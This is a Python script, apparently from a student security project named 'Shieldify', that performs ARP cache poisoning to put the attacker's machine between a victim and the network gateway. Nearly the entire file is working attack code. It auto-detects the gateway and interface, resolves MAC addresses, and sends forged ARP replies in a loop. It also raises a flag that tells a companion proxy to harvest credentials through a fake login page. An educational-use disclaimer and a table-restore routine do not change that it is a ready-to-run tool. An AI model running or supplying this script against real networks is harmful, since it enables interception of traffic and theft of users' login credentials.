# =============================================================================
# arp_spoof.py — ARP Cache Poisoning Script
# =============================================================================
#
# FOR EDUCATIONAL / FYP DEMO PURPOSES ONLY.
# Do NOT use this on any network without explicit written permission.
#
# What this script does:
#   Performs a classic Man-in-the-Middle ARP poisoning attack:
#   1. Tells the VICTIM  that the attacker's MAC address is the gateway's IP.
#   2. Tells the GATEWAY that the attacker's MAC address is the victim's IP.
#   Both parties cache the fake entries, routing all traffic through the
#   attacker's machine.  Combined with IP-forwarding + a fake login page
#   (server.py), the attacker can intercept credentials transparently.
#
# How to find VICTIM_IP:
#   Windows : arp -a        (look for the target host's entry)
#   Linux   : arp-scan -l  or  nmap -sn 192.168.x.0/24
#
# How to find GATEWAY_IP:
#   Windows : ipconfig           (look for "Default Gateway")
#   Linux   : ip route | grep default   or   route -n
#
# Privileges required:
#   Windows : Run terminal / script as Administrator
#   Linux   : Run with sudo
#
# Dependencies: scapy  (pip install scapy)
# =============================================================================

import sys
import time
import subprocess
import re
from pathlib import Path

try:
    from scapy.all import ARP, Ether, srp, sendp, conf
except ImportError:
    sys.exit("[!] Scapy is not installed.  Run: pip install scapy")

# Flag file — proxy reads this to know if attack is active
BASE_DIR    = Path(__file__).resolve().parent
ATTACK_FLAG = BASE_DIR.parent / "logs" / "attack_active.flag"

conf.verb = 0


# ── Auto-detect: default gateway from Windows routing table ──────────────────
def auto_detect_gateway() -> str:
    try:
        out = subprocess.check_output(["ipconfig"], text=True, timeout=5)
        for line in out.splitlines():
            if "Default Gateway" in line:
                m = re.search(r'(\d{1,3}(?:\.\d{1,3}){3})', line)
                if m and m.group(1) != "0.0.0.0":
                    return m.group(1)
    except Exception:
        pass
    return ""


# ── List all scapy interfaces with their IPs ─────────────────────────────────
def list_ifaces() -> list[tuple[str, str]]:
    """Return list of (name, ip) for all scapy-visible interfaces."""
    from scapy.all import IFACES
    result = []
    for iface in IFACES.values():
        name = iface.name if hasattr(iface, "name") else str(iface)
        ip   = getattr(iface, "ip", "") or ""
        result.append((name, ip))
    return result


# ── Auto-detect: pick the interface with a non-loopback, non-169 IP ───────────
def auto_detect_iface() -> str:
    for name, ip in list_ifaces():
        if ip and not ip.startswith("127.") and not ip.startswith("169."):
            return name
    return "Wi-Fi"


# ── Helper: read MAC from Windows ARP cache (fast, no packet needed) ──────────
def mac_from_arp_cache(ip: str) -> str:
    """Read the MAC for ip from the OS ARP table — works even if device is asleep."""
    try:
        out = subprocess.check_output(["arp", "-a"], text=True, timeout=5)
        for line in out.splitlines():
            if ip in line:
                # ARP output: '  192.168.x.y    aa-bb-cc-dd-ee-ff  dynamic'
                mac = re.search(r'([0-9a-f]{2}[:\-]){5}[0-9a-f]{2}', line, re.I)
                if mac:
                    return mac.group(0).replace("-", ":")
    except Exception:
        pass
    return ""


# ── Helper: resolve MAC — ping first to wake device, then ARP probe ───────────
def get_mac(ip: str) -> str:
    # Step 1: ping to populate OS ARP cache
    subprocess.call(
        ["ping", "-n", "2", "-w", "500", ip],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )

    # Step 2: check OS ARP cache first (fastest, most reliable)
    mac = mac_from_arp_cache(ip)
    if mac:
        return mac

    # Step 3: scapy ARP probe as fallback
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    answered, _ = srp(pkt, timeout=4, retry=3, iface=conf.iface)
    if answered:
        return answered[0][1].hwsrc

    raise RuntimeError(
        f"[!] Could not resolve MAC for {ip}.\n"
        f"    Make sure the device is ON, screen awake, and on the same WiFi."
    )


# ── Spoof: send a fake ARP reply to poison target's cache ────────────────────
def spoof(target_ip: str, spoof_ip: str, target_mac: str) -> None:
    """
    Send an ARP reply to target_ip claiming that spoof_ip is at *our* MAC.
    target_mac is passed in to avoid repeated lookups in the hot loop.
    """
    pkt = ARP(
        op=2,          # ARP reply (is-at)
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip,
        # hwsrc defaults to the attacker's own MAC — that's the poison
    )
    sendp(Ether(dst=target_mac) / pkt, verbose=False, iface=conf.iface)


# ── Restore: send correct ARP replies to undo the poisoning ──────────────────
def restore(target_ip: str, real_ip: str,
            target_mac: str, real_mac: str) -> None:
    """Send 5 correct ARP replies to flush the poisoned cache entry."""
    pkt = ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=real_ip,
        hwsrc=real_mac,
    )
    sendp(Ether(dst=target_mac) / pkt, count=5, verbose=False, iface=conf.iface)


# ── Main ──────────────────────────────────────────────────────────────────────
def main() -> None:
    print("=" * 60)
    print("  Shieldify — ARP Spoof")
    print("=" * 60)

    # ── Auto-detect defaults ──────────────────────────────────────────────────
    detected_gw    = auto_detect_gateway()
    detected_iface = auto_detect_iface()

    # ── Prompt for victim IP (always required) ────────────────────────────────
    victim_ip = ""
    while not victim_ip.strip():
        victim_ip = input("[?] Enter VICTIM IP   (e.g. 192.168.1.50) : ").strip()

    # ── Prompt for gateway IP (default = auto-detected) ───────────────────────
    gw_prompt = f"[?] Enter GATEWAY IP  (default: {detected_gw}) : " if detected_gw \
                else "[?] Enter GATEWAY IP  (e.g. 192.168.1.1) : "
    gateway_ip = input(gw_prompt).strip() or detected_gw
    if not gateway_ip:
        sys.exit("[!] Gateway IP is required.")

    # ── Prompt for network interface (default = auto-detected) ────────────────
    ifaces = list_ifaces()
    print("\n[*] Available interfaces:")
    for n, ip in ifaces:
        marker = "  <-- default" if n == detected_iface else ""
        print(f"      {n}  ({ip}){marker}")
    print()

    iface_input = input(
        f"[?] Enter interface   (default: {detected_iface}) : "
    ).strip() or detected_iface

    # Validate — scapy needs the exact name
    valid_names = [n for n, _ in ifaces]
    if iface_input not in valid_names:
        print(f"[!] '{iface_input}' not found. Available: {', '.join(valid_names)}")
        iface_input = input("[?] Re-enter interface name exactly as shown above: ").strip()

    # Apply chosen interface globally so all scapy calls use it
    conf.iface = iface_input

    print()
    print(f"[*] Victim    : {victim_ip}")
    print(f"[*] Gateway   : {gateway_ip}")
    print(f"[*] Interface : {iface_input}")
    print()

    print(f"[*] Resolving MAC addresses (pinging first)...")
    try:
        victim_mac  = get_mac(victim_ip)
        gateway_mac = get_mac(gateway_ip)
    except RuntimeError as exc:
        sys.exit(str(exc))

    print(f"[*] Victim  : {victim_ip}  →  {victim_mac}")
    print(f"[*] Gateway : {gateway_ip}  →  {gateway_mac}")
    print(f"[*] Starting ARP poisoning. Press Ctrl+C to stop.\n")

    # Signal proxy to start stealing credentials
    ATTACK_FLAG.parent.mkdir(parents=True, exist_ok=True)
    ATTACK_FLAG.write_text("active")
    print(f"[*] Attack flag set — proxy is now stealing credentials.\n")

    packets_sent = 0
    try:
        while True:
            # Poison victim  — tell it WE are the gateway
            spoof(victim_ip,  gateway_ip, victim_mac)
            # Poison gateway — tell it WE are the victim
            spoof(gateway_ip, victim_ip,  gateway_mac)

            packets_sent += 2
            print(f"\r[*] Poisoning victim: {victim_ip}  "
                  f"(packets sent: {packets_sent})", end="", flush=True)
            time.sleep(1)

    except KeyboardInterrupt:
        print(f"\n\n[*] Attack stopped. Restoring ARP tables...")
        restore(victim_ip,  gateway_ip, victim_mac,  gateway_mac)
        restore(gateway_ip, victim_ip,  gateway_mac, victim_mac)
        ATTACK_FLAG.unlink(missing_ok=True)
        print("[*] ARP tables restored. Credential stealing stopped.")


if __name__ == "__main__":
    main()
